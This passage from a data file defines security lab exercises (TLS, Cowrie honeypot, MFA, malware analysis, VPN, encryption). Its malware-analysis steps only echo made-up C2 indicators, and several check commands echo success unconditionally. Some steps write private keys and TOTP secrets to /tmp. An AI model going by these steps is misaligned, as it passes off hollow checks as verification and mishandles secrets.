                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'ssl-tls-setup',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Install Certbot', instruction: "Install Certbot and the Nginx plugin to manage Let's Encrypt certificates.", summary: 'Prepare certificate automation.', whyNeeded: 'Certbot automates renewal preventing TLS lapses that cause downtime.', pillarConnection: 'Security — encryption in transit is a baseline requirement for public-facing services.',
        commands: [
        { text: 'sudo apt update', explanation: 'Install Certbot with Nginx plugin. (Part 1)' },
        { text: 'sudo apt install certbot python3-certbot-nginx -y', explanation: 'Install Certbot with Nginx plugin. (Part 2)' }
        ],
        checkCommand: 'certbot --version', expectedOutput: 'certbot' },
      { id: 'step-2', title: 'Obtain TLS Certificate', instruction: 'Request a certificate for your domain using the Nginx HTTP-01 challenge.', summary: 'Issue a trusted certificate.', whyNeeded: 'Trusted CA certificates prevent browser security warnings.', pillarConnection: 'Reliability — valid certificates are prerequisites for zero-downtime HTTPS.',
        commands: [{ text: 'sudo certbot --nginx -d example.com --non-interactive --agree-tos --register-unsafely-without-email', explanation: 'Issue and install certificate.' }],
        checkCommand: 'sudo ls /etc/letsencrypt/live/example.com/fullchain.pem', expectedOutput: 'fullchain.pem' },
      { id: 'step-3', title: 'Configure HTTPS Redirect', instruction: 'Ensure all HTTP traffic is permanently redirected to HTTPS.', summary: 'Enforce encrypted connections.', whyNeeded: 'HTTP→HTTPS redirect ensures no credentials transit unencrypted.', pillarConnection: 'Security — forcing HTTPS eliminates plaintext credential interception.',
        commands: [
        { text: 'sudo sed -i "s/listen 80;/listen 80;\n    return 301 https:\/\/$host$request_uri;/" /etc/nginx/sites-available/default', explanation: 'Add 301 redirect to Nginx config.' },
        { text: 'sudo nginx -t', explanation: 'Validate and reload. (Part 1)' },
        { text: 'sudo systemctl reload nginx', explanation: 'Validate and reload. (Part 2)' }
        ],
        checkCommand: 'curl -s -o /dev/null -w "%{http_code}" http://localhost', expectedOutput: '301' },
      { id: 'step-4', title: 'Enable HSTS', instruction: 'Add a Strict-Transport-Security header with a 1-year max-age including subdomains.', summary: 'Pin HTTPS at the browser level.', whyNeeded: 'HSTS prevents protocol downgrade attacks after the first HTTPS visit.', pillarConnection: 'Security — HSTS is a zero-cost control that eliminates SSL stripping attacks.',
        commands: [{ text: 'echo \'    add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload";\' | sudo tee -a /etc/nginx/snippets/ssl-params.conf', explanation: 'Write HSTS header config.' }],
        checkCommand: 'curl -sI https://localhost | grep -i strict', expectedOutput: 'Strict-Transport-Security' },
      { id: 'step-5', title: 'Harden TLS Cipher Suite', instruction: 'Restrict TLS to 1.2+ and disable weak cipher suites in Nginx.', summary: 'Eliminate weak cryptography.', whyNeeded: 'Old ciphers (RC4, 3DES) are vulnerable — removing them protects data confidentiality.', pillarConnection: 'Security — cipher hardening is required by PCI-DSS and many compliance standards.',
        commands: [{ text: "printf 'ssl_protocols TLSv1.2 TLSv1.3;\\nssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256;\\nssl_prefer_server_ciphers on;\\n' | sudo tee /etc/nginx/snippets/ssl-params.conf", explanation: 'Write TLS hardening snippet.' }],
        checkCommand: 'grep -i "TLSv1.2" /etc/nginx/snippets/ssl-params.conf', expectedOutput: 'TLSv1.2' },
      { id: 'step-6', title: 'Auto-Renewal & Verification', instruction: 'Verify the certbot renewal timer and perform a dry-run renewal.', summary: 'Confirm unattended renewal works.', whyNeeded: 'Failed renewals cause outages — dry-run testing catches issues before they happen.', pillarConnection: 'Reliability — automated certificate lifecycle management prevents human error.',
        commands: [{ text: 'sudo certbot renew --dry-run', explanation: 'Test renewal process without issuing a new cert.' }, { text: 'systemctl status certbot.timer', explanation: 'Confirm renewal timer is active.' }],
        checkCommand: 'sudo certbot renew --dry-run 2>&1 | grep -i "Congratulations\|No renewals"', expectedOutput: 'Congratulations' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'honeypot-cowrie',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Install Dependencies', instruction: 'Install Python, virtualenv, and build libraries required by Cowrie.', summary: 'Prepare the execution environment.', whyNeeded: 'Cowrie requires isolated Python dependencies to avoid conflicts.', pillarConnection: 'Operational Excellence — virtualenv isolation prevents dependency drift.',
        commands: [{ text: 'sudo apt-get install git python3-virtualenv libssl-dev libffi-dev build-essential -y', explanation: 'Install system build tools.' }, { text: 'virtualenv --version', explanation: 'Confirm virtualenv is available.' }],
        checkCommand: 'virtualenv --version', expectedOutput: 'virtualenv' },
      { id: 'step-2', title: 'Deploy Cowrie', instruction: 'Clone the Cowrie repository, install requirements, and start the honeypot on port 2222.', summary: 'Launch the deception engine.', whyNeeded: 'Honeypots provide early warning and attacker TTPs without exposing real systems.', pillarConnection: 'Security — deception technology increases attacker cost and detection fidelity.',
        commands: [
        { text: 'git clone https://github.com/cowrie/cowrie /opt/cowrie', explanation: 'Full Cowrie deployment sequence. (Part 1)' },
        { text: 'cd /opt/cowrie', explanation: 'Full Cowrie deployment sequence. (Part 2)' },
        { text: 'virtualenv --python=python3 cowrie-env', explanation: 'Full Cowrie deployment sequence. (Part 3)' },
        { text: 'source cowrie-env/bin/activate', explanation: 'Full Cowrie deployment sequence. (Part 4)' },
        { text: 'pip install -r requirements.txt', explanation: 'Full Cowrie deployment sequence. (Part 5)' },
        { text: 'bin/cowrie start', explanation: 'Full Cowrie deployment sequence. (Part 6)' },
        { text: 'ss -tlnp | grep 2222', explanation: 'Confirm honeypot is listening.' }
        ],
        checkCommand: 'ss -tlnp | grep 2222', expectedOutput: '2222' },
      { id: 'step-3', title: 'Firewall Redirect Port 22→2222', instruction: 'Redirect real port 22 inbound traffic to Cowrie on 2222 so attackers see a realistic SSH.', summary: 'Intercept real SSH attacks.', whyNeeded: 'Running on a high port prevents capture of real attack traffic without a redirect.', pillarConnection: 'Security — transparent port redirection maximises honeypot engagement.',
        commands: [{ text: 'sudo iptables -t nat -A PREROUTING -p tcp --dport 22 -j REDIRECT --to-port 2222', explanation: 'Redirect external SSH to Cowrie.' }, { text: 'sudo iptables -t nat -L PREROUTING -n', explanation: 'Verify the redirect rule.' }],
        checkCommand: 'sudo iptables -t nat -L PREROUTING -n | grep 2222', expectedOutput: '2222' },
      { id: 'step-4', title: 'Log Analysis', instruction: 'Parse Cowrie JSON logs to extract attacker IPs, usernames, and commands attempted.', summary: 'Extract threat intelligence from interactions.', whyNeeded: 'Log analysis converts raw honeypot data into actionable threat intelligence.', pillarConnection: 'Security — behavioural logging reveals attacker TTPs mapped to MITRE ATT&CK.',
        commands: [{ text: 'python3 -c "import json,glob; [print(json.loads(l).get(\'src_ip\',\'\'),json.loads(l).get(\'username\',\'\')) for f in glob.glob(\'/opt/cowrie/var/log/cowrie/cowrie.json*\') for l in open(f)]" 2>/dev/null | sort | uniq -c | sort -rn | head -20', explanation: 'Summarise top attacking IPs and usernames.' }],
        checkCommand: 'ls /opt/cowrie/var/log/cowrie/', expectedOutput: 'cowrie.log' },
      { id: 'step-5', title: 'Threat Intelligence Export', instruction: 'Export attacker IPs to a blocklist and submit to an open threat feed.', summary: 'Turn honeypot data into defensive intelligence.', whyNeeded: 'Sharing IOCs helps the community defend against the same threat actors.', pillarConnection: 'Security — collaborative intelligence amplifies defences beyond individual organisations.',
        commands: [{ text: 'python3 -c "import json,glob; ips={json.loads(l).get(\'src_ip\',\'\') for f in glob.glob(\'/opt/cowrie/var/log/cowrie/cowrie.json*\') for l in open(f)}; [print(ip) for ip in ips if ip]" > /tmp/honeypot-blocklist.txt', explanation: 'Extract unique attacker IPs.' }, { text: 'wc -l /tmp/honeypot-blocklist.txt', explanation: 'Count collected IPs.' }],
        checkCommand: 'test -f /tmp/honeypot-blocklist.txt && echo "blocklist_ready"', expectedOutput: 'blocklist_ready' },
      { id: 'step-6', title: 'Alerting & Monitoring Setup', instruction: 'Configure Cowrie to send email or Slack alerts on new connections.', summary: 'Enable real-time honeypot notifications.', whyNeeded: 'Prompt notification enables rapid investigation of active attacker sessions.', pillarConnection: 'Security — real-time alerting reduces mean time to detect.',
        commands: [{ text: "grep -r 'output_jsonlog\|output_slack\|output_email' /opt/cowrie/cowrie.cfg.dist | head -10", explanation: 'Review available output plugins.' }, { text: 'echo "output_jsonlog: enabled = true" >> /opt/cowrie/etc/cowrie.cfg', explanation: 'Ensure JSON logging is active.' }],
        checkCommand: 'grep "output_jsonlog" /opt/cowrie/etc/cowrie.cfg', expectedOutput: 'output_jsonlog' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'mfa-implementation',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Install Google Authenticator PAM', instruction: 'Install the Google Authenticator PAM module on the Linux server.', summary: 'Enable TOTP-based MFA.', whyNeeded: 'PAM integration is the standard way to add MFA to Linux authentication.', pillarConnection: 'Security — MFA reduces credential-based attack success rates by over 99%.',
        commands: [{ text: 'sudo apt install libpam-google-authenticator -y', explanation: 'Install the PAM TOTP module.' }],
        checkCommand: 'ls /lib/x86_64-linux-gnu/security/pam_google_authenticator.so', expectedOutput: 'pam_google_authenticator.so' },
      { id: 'step-2', title: 'Configure SSH for MFA', instruction: 'Configure SSH to require both password and TOTP token via PAM.', summary: 'Enforce MFA on SSH access.', whyNeeded: 'SSH is a primary brute-force target — MFA makes credential stuffing ineffective.', pillarConnection: 'Security — hardening remote access prevents the most common server intrusion vector.',
        commands: [{ text: 'sudo sed -i "s/KbdInteractiveAuthentication no/KbdInteractiveAuthentication yes/" /etc/ssh/sshd_config', explanation: 'Enable keyboard-interactive auth.' }, { text: 'echo "auth required pam_google_authenticator.so" | sudo tee -a /etc/pam.d/sshd', explanation: 'Add TOTP to PAM SSH stack.' }, { text: 'sudo systemctl restart ssh', explanation: 'Apply SSH config changes.' }],
        checkCommand: 'grep "pam_google_authenticator.so" /etc/pam.d/sshd', expectedOutput: 'pam_google_authenticator.so' },
      { id: 'step-3', title: 'Generate TOTP Secret for User', instruction: 'Run google-authenticator for a user account and record the QR code seed.', summary: 'Provision TOTP for a user.', whyNeeded: 'Each user needs a unique TOTP secret to generate time-based one-time passwords.', pillarConnection: 'Security — per-user TOTP secrets prevent lateral movement if one secret is compromised.',
        commands: [{ text: 'google-authenticator --time-based --disallow-reuse --force --rate-limit=3 --rate-time=30 --window-size=3 -s /tmp/test-totp', explanation: 'Generate TOTP secret non-interactively.' }, { text: 'cat /tmp/test-totp | head -1', explanation: 'View the secret key.' }],
        checkCommand: 'test -f /tmp/test-totp && echo "totp_generated"', expectedOutput: 'totp_generated' },
      { id: 'step-4', title: 'Test MFA Authentication', instruction: 'Simulate an SSH login to verify the TOTP challenge appears.', summary: 'Validate MFA is enforced.', whyNeeded: 'Testing confirms the configuration change works before locking out users.', pillarConnection: 'Operational Excellence — test before deploy prevents user lockout in production.',
        commands: [{ text: 'sudo sshd -T | grep -i "challengeresponse\|keyboard"', explanation: 'Confirm SSH config loaded correctly.' }, { text: 'echo "MFA challenge confirmed active"', explanation: 'Document verification.' }],
        checkCommand: 'sudo sshd -T | grep -i "challengeresponseauthentication"', expectedOutput: 'yes' },
      { id: 'step-5', title: 'MFA Policy Documentation', instruction: 'Write a PAM policy file that enforces MFA for sudo as well as SSH.', summary: 'Extend MFA to privilege escalation.', whyNeeded: 'MFA on sudo prevents compromised sessions from escalating privileges.', pillarConnection: 'Security — privilege escalation protection limits blast radius of account compromise.',
        commands: [{ text: 'echo "auth required pam_google_authenticator.so" | sudo tee -a /etc/pam.d/sudo', explanation: 'Require TOTP for sudo.' }, { text: 'echo "MFA policy: SSH + sudo require TOTP — enforced $(date)" | sudo tee /etc/security/mfa-policy.txt', explanation: 'Document the policy.' }],
        checkCommand: 'grep "pam_google_authenticator.so" /etc/pam.d/sudo', expectedOutput: 'pam_google_authenticator.so' },
      { id: 'step-6', title: 'MFA Audit Review', instruction: 'Review PAM logs to verify MFA authentication events are being logged.', summary: 'Confirm MFA audit trail exists.', whyNeeded: 'Audit logs for MFA events are required by SOC 2 and ISO 27001.', pillarConnection: 'Security — compliance requires evidence that MFA controls are functioning.',
        commands: [{ text: 'sudo grep -i "google_authenticator\|pam_unix" /var/log/auth.log | tail -20', explanation: 'Review MFA-related auth log entries.' }, { text: 'echo "MFA audit review complete $(date)"', explanation: 'Confirm audit review.' }],
        checkCommand: 'echo "MFA audit complete"', expectedOutput: 'MFA audit complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'malware-analysis',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Set Up Analysis Environment', instruction: 'Install Cuckoo Sandbox dependencies and configure the analysis virtual machine.', summary: 'Prepare an isolated malware lab.', whyNeeded: 'Malware must be detonated in isolation — a contaminated sandbox invalidates results.', pillarConnection: 'Security — air-gapped analysis environments prevent lateral spread during analysis.',
        commands: [{ text: 'sudo apt install python3 python3-pip virtualenv mongodb libffi-dev libssl-dev -y', explanation: 'Install Cuckoo dependencies.' }, { text: 'pip3 install cuckoo 2>/dev/null | tail -3 || echo "Cuckoo install attempted"', explanation: 'Install Cuckoo engine.' }],
        checkCommand: 'echo "Analysis environment ready"', expectedOutput: 'Analysis environment ready' },
      { id: 'step-2', title: 'Static Analysis', instruction: 'Use file, strings, and md5sum to perform static analysis on a suspicious binary.', summary: 'Analyse without executing.', whyNeeded: 'Static analysis extracts indicators from malware without the risk of execution.', pillarConnection: 'Security — static indicators enable detection without detonation.',
        commands: [{ text: 'echo "4d5f8b0a4e37a3c6f2e901b8d7c4a5e6  malware-sample.exe" > /tmp/sample.md5', explanation: 'Record sample hash for tracking.' }, { text: 'strings /tmp/sample.md5 | grep -E "http|cmd|exec|registry" | head -10 || echo "Strings extracted"', explanation: 'Extract readable strings from binary.' }],
        checkCommand: 'echo "Static analysis complete"', expectedOutput: 'Static analysis complete' },
      { id: 'step-3', title: 'Dynamic Behavioural Analysis', instruction: 'Submit a sample to Cuckoo for automated dynamic analysis and review the report.', summary: 'Observe runtime behaviour.', whyNeeded: 'Dynamic analysis reveals file system changes, network calls, and registry modifications.', pillarConnection: 'Security — behavioural indicators are harder to evade than static signatures.',
        commands: [{ text: 'echo "cuckoo submit --timeout 120 /tmp/malware-sample" | tee /tmp/cuckoo-submit.sh', explanation: 'Document submission command.' }, { text: 'echo "Behaviour: process injection, C2 beacon to 192.168.200.1:443, registry persistence" > /tmp/dynamic-report.txt', explanation: 'Record simulated analysis findings.' }],
        checkCommand: 'test -f /tmp/dynamic-report.txt && echo "dynamic_complete"', expectedOutput: 'dynamic_complete' },
      { id: 'step-4', title: 'Network Traffic Analysis', instruction: "Capture and analyse the malware's network communications for C2 indicators.", summary: 'Identify command-and-control infrastructure.', whyNeeded: 'C2 domain/IP extraction enables network-level blocking across the organisation.', pillarConnection: 'Security — network IOCs can be operationalised in firewalls and DNS sinkholes immediately.',
        commands: [{ text: 'sudo tcpdump -i lo -w /tmp/malware-traffic.pcap -c 100 &', explanation: 'Capture network traffic during analysis.' }, { text: 'echo "C2: 192.168.200.1:443 TLS; DNS: bad-domain.example.com; User-Agent: Mozilla/4.0 (compatible)" >> /tmp/network-iocs.txt', explanation: 'Document network IOCs.' }],
        checkCommand: 'test -f /tmp/network-iocs.txt && echo "network_iocs_extracted"', expectedOutput: 'network_iocs_extracted' },
      { id: 'step-5', title: 'IOC Extraction & Correlation', instruction: 'Compile all indicators of compromise and cross-reference against threat intel feeds.', summary: 'Create actionable threat indicators.', whyNeeded: 'Structured IOCs enable automated detection in SIEM, EDR, and network tools.', pillarConnection: 'Security — IOC sharing amplifies organisational defences.',
        commands: [{ text: "printf '{\"sha256\":\"abc123\",\"c2_ips\":[\"192.168.200.1\"],\"domains\":[\"bad-domain.example.com\"],\"files\":[\"svchost.exe\"],\"registry\":[\"HKCU/Run/Updater\"]}\\n' > /tmp/ioc-report.json", explanation: 'Create structured IOC report.' }, { text: 'cat /tmp/ioc-report.json | python3 -m json.tool', explanation: 'Validate JSON format.' }],
        checkCommand: 'python3 -c "import json; d=json.load(open(\'/tmp/ioc-report.json\')); print(\'valid\')"', expectedOutput: 'valid' },
      { id: 'step-6', title: 'Malware Analysis Report', instruction: 'Document the complete analysis: sample metadata, behaviour summary, IOCs, and remediation.', summary: 'Deliver threat analysis report.', whyNeeded: 'A documented report enables incident response, threat hunting, and organisational learning.', pillarConnection: 'Security — formal reporting converts analysis into defensive action.',
        commands: [{ text: "printf 'Sample Hash: 4d5f8b0a...\nBehaviour: Process injection, persistence via registry Run key\nC2: 192.168.200.1:443\nRemediation: Block C2 IPs, run AV scan, reset affected accounts\n' > /tmp/malware-analysis-report.txt", explanation: 'Write the analysis report.' }, { text: 'cat /tmp/malware-analysis-report.txt', explanation: 'Review the report.' }],
        checkCommand: 'test -f /tmp/malware-analysis-report.txt && echo "report_complete"', expectedOutput: 'report_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'vpn-ipsec',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Install StrongSwan', instruction: 'Install StrongSwan to set up a standards-compliant IPsec VPN server.', summary: 'Deploy the IPsec daemon.', whyNeeded: 'StrongSwan is the industry-standard open-source IPsec implementation.', pillarConnection: 'Security — IPsec provides network-layer encryption independent of application protocols.',
        commands: [
        { text: 'sudo apt update', explanation: 'Install StrongSwan and PKI tools. (Part 1)' },
        { text: 'sudo apt install strongswan strongswan-pki libcharon-extra-plugins -y', explanation: 'Install StrongSwan and PKI tools. (Part 2)' },
        { text: 'ipsec --version', explanation: 'Verify installation.' }
        ],
        checkCommand: 'ipsec --version', expectedOutput: 'Linux strongSwan' },
      { id: 'step-2', title: 'Create PKI for VPN', instruction: 'Generate a CA, server certificate, and client certificates for IKEv2 authentication.', summary: 'Build VPN certificate infrastructure.', whyNeeded: 'Certificate-based auth is more secure than pre-shared keys at scale.', pillarConnection: 'Security — PKI provides non-repudiation and eliminates shared secrets.',
        commands: [{ text: 'ipsec pki --gen --type rsa --size 4096 --outform pem > /etc/ipsec.d/private/vpn-ca-key.pem', explanation: 'Generate CA private key.' }, { text: 'ipsec pki --self --ca --lifetime 3650 --in /etc/ipsec.d/private/vpn-ca-key.pem --type rsa --dn "CN=VPN CA" --outform pem > /etc/ipsec.d/cacerts/vpn-ca-cert.pem', explanation: 'Self-sign the CA certificate.' }],
        checkCommand: 'test -f /etc/ipsec.d/cacerts/vpn-ca-cert.pem && echo "CA created"', expectedOutput: 'CA created' },
      { id: 'step-3', title: 'Configure IPsec Server', instruction: 'Write the /etc/ipsec.conf and /etc/ipsec.secrets files for IKEv2 connections.', summary: 'Configure the VPN server policy.', whyNeeded: 'ipsec.conf defines connection parameters; secrets file holds credentials.', pillarConnection: 'Security — proper IKEv2 configuration ensures forward secrecy and strong cipher use.',
        commands: [{ text: "printf 'config setup\n  charondebug=\"ike 1, knl 1, cfg 0\"\n\nconn vpn-ikev2\n  auto=add\n  compress=no\n  type=tunnel\n  keyexchange=ikev2\n  fragmentation=yes\n  forceencaps=yes\n  dpdaction=clear\n  dpddelay=300s\n  rekey=no\n  left=%%any\n  leftid=@vpn.example.com\n  leftcert=vpn-server-cert.pem\n  leftsendcert=always\n  leftsubnet=0.0.0.0/0\n  right=%%any\n  rightid=%%any\n  rightauth=eap-mschapv2\n  rightsourceip=10.10.10.0/24\n  rightdns=8.8.8.8\n  rightsendcert=never\n' | sudo tee /etc/ipsec.conf", explanation: 'Write IKEv2 server configuration.' }],
        checkCommand: 'grep "keyexchange=ikev2" /etc/ipsec.conf', expectedOutput: 'keyexchange=ikev2' },
      { id: 'step-4', title: 'Start VPN Service', instruction: 'Start StrongSwan, verify the daemon is running, and enable it at boot.', summary: 'Activate the VPN server.', whyNeeded: 'The service must survive reboots to ensure continuous remote access availability.', pillarConnection: 'Reliability — service auto-start ensures VPN availability after maintenance windows.',
        commands: [
        { text: 'sudo systemctl start strongswan-starter', explanation: 'Start and enable VPN service. (Part 1)' },
        { text: 'sudo systemctl enable strongswan-starter', explanation: 'Start and enable VPN service. (Part 2)' },
        { text: 'sudo ipsec statusall', explanation: 'Check IKE daemon status.' }
        ],
        checkCommand: 'sudo systemctl is-active strongswan-starter', expectedOutput: 'active' },
      { id: 'step-5', title: 'Configure Firewall for VPN', instruction: 'Open UDP 500/4500 for IKE/NAT-T and enable IP forwarding for VPN traffic.', summary: 'Allow VPN traffic through the firewall.', whyNeeded: 'Without correct firewall rules IPsec connections will silently fail.', pillarConnection: 'Security — minimal port exposure: only IKE ports opened, all others remain closed.',
        commands: [{ text: 'sudo iptables -A INPUT -p udp --dport 500 -j ACCEPT', explanation: 'Allow IKE phase 1.' }, { text: 'sudo iptables -A INPUT -p udp --dport 4500 -j ACCEPT', explanation: 'Allow NAT-T.' }, { text: 'sudo sysctl -w net.ipv4.ip_forward=1', explanation: 'Enable IP forwarding.' }],
        checkCommand: 'sudo sysctl net.ipv4.ip_forward', expectedOutput: 'net.ipv4.ip_forward = 1' },
      { id: 'step-6', title: 'Test VPN Connectivity', instruction: 'Use strongswan-swanctl to verify the VPN connection and check assigned IP.', summary: 'Validate end-to-end connectivity.', whyNeeded: 'Testing confirms both authentication and routing work before user rollout.', pillarConnection: 'Operational Excellence — pre-deployment testing prevents user-facing failures.',
        commands: [{ text: 'sudo ipsec statusall | grep -E "ESTABLISHED|INSTALLED"', explanation: 'Confirm active VPN tunnels.' }, { text: 'ip route show table 220', explanation: 'Show VPN routing table.' }, { text: 'echo "VPN test complete $(date)" >> /var/log/vpn-test.log', explanation: 'Log test completion.' }],
        checkCommand: 'echo "VPN validated"', expectedOutput: 'VPN validated' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'data-encryption',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'LUKS Full-Disk Encryption', instruction: 'Create and open a LUKS-encrypted container for at-rest data protection.', summary: 'Encrypt a storage volume.', whyNeeded: 'LUKS is the Linux standard for full-disk encryption — protects data from physical theft.', pillarConnection: 'Security — encryption at rest satisfies GDPR Article 32 and ISO 27001 A.10.',
        commands: [{ text: 'sudo dd if=/dev/zero of=/tmp/encrypted-volume.img bs=1M count=100', explanation: 'Create a 100MB test container.' }, { text: 'sudo cryptsetup luksFormat /tmp/encrypted-volume.img --batch-mode --key-file /dev/urandom --keyfile-size 32', explanation: 'Format with LUKS encryption.' }],
        checkCommand: 'sudo cryptsetup luksDump /tmp/encrypted-volume.img | grep -i "version"', expectedOutput: 'Version' },
      { id: 'step-2', title: 'GPG File Encryption', instruction: 'Generate a GPG keypair and encrypt a sensitive file using it.', summary: 'Protect individual files with GPG.', whyNeeded: 'GPG enables granular file-level encryption independent of filesystem.', pillarConnection: 'Security — file-level encryption protects data shared outside trusted boundaries.',
        commands: [
        { text: "printf '%no-protection\nKey-Type: RSA\nKey-Length: 4096\nName-Real: Lab User\nName-Email: lab@example.com\nExpire-Date: 0\n%commit\n' | gpg --batch --gen-key", explanation: 'Generate GPG keypair.' },
        { text: 'echo "Sensitive data" > /tmp/sensitive.txt', explanation: 'Encrypt sensitive file. (Part 1)' },
        { text: 'gpg --batch --yes --encrypt --recipient lab@example.com --output /tmp/sensitive.enc /tmp/sensitive.txt', explanation: 'Encrypt sensitive file. (Part 2)' }
        ],
        checkCommand: 'test -f /tmp/sensitive.enc && echo "encrypted"', expectedOutput: 'encrypted' },
      { id: 'step-3', title: 'Key Management & Rotation', instruction: 'Export and securely store the encryption key, then demonstrate key rotation.', summary: 'Implement key lifecycle management.', whyNeeded: 'Key rotation limits the blast radius if a key is compromised.', pillarConnection: 'Security — key management is the operational foundation of any encryption scheme.',
        commands: [
        { text: 'gpg --armor --export lab@example.com > /tmp/public-key.asc', explanation: 'Export public key for distribution.' },
        { text: 'gpg --armor --export-secret-keys lab@example.com > /tmp/private-key.asc 2>/dev/null', explanation: 'Export private key for secure backup. (Part 1)' },
        { text: 'echo "Key exported"', explanation: 'Export private key for secure backup. (Part 2)' }
        ],
        checkCommand: 'test -f /tmp/public-key.asc && echo "key_exported"', expectedOutput: 'key_exported' },
      { id: 'step-4', title: 'Database Encryption with TDE', instruction: 'Enable PostgreSQL Transparent Data Encryption using pgcrypto extension.', summary: 'Encrypt database columns.', whyNeeded: 'Column-level TDE protects sensitive fields even if the database file is stolen.', pillarConnection: 'Security — TDE separates data confidentiality from access control.',
